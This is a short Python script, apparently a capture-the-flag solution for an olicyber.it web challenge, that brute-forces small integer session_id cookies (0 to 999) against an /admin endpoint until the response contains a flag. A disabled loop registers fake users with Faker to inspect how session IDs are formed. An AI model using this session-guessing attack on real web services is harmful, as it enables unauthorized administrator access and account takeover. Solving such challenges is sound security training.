from pprint import pprint
import sys
from tqdm import tqdm

import requests
from faker import Faker
from requests.sessions import RequestsCookieJar

ENDPOINT = "http://too-small-reminder.challs.olicyber.it"
faker = Faker()


def register(username: str, password: str) -> str:
    response = requests.post(
        f"{ENDPOINT}/register",
        json={
            "username": username,
            "password": password,
        },
    )

    return response.text


def login(username: str, password: str) -> requests.Response:
    response = requests.post(
        f"{ENDPOINT}/login",
        json={
            "username": username,
            "password": password,
        },
    )

    return response


def admin(session_id: int) -> str:
    response = requests.get(
        f"{ENDPOINT}/admin", cookies={"session_id": str(session_id)}
    )

    return response.text


for i in range(20):
    break
    username = faker.user_name()
    password = faker.password()

    # print(f"Registering with {username=}, {password=}")

    register(username, password)

    logged_in_user = login(username, password)

    session_id = logged_in_user.cookies.get("session_id")

    print(
        f"{session_id}, {bin(int(session_id))}, {hex(int(session_id))}, {oct(int(session_id))}"
    )

for i in tqdm(range(1000)):
    output = admin(i)
    if "flag" in output.lower():
        print(output)
        sys.exit(0)
    tqdm.write(output)
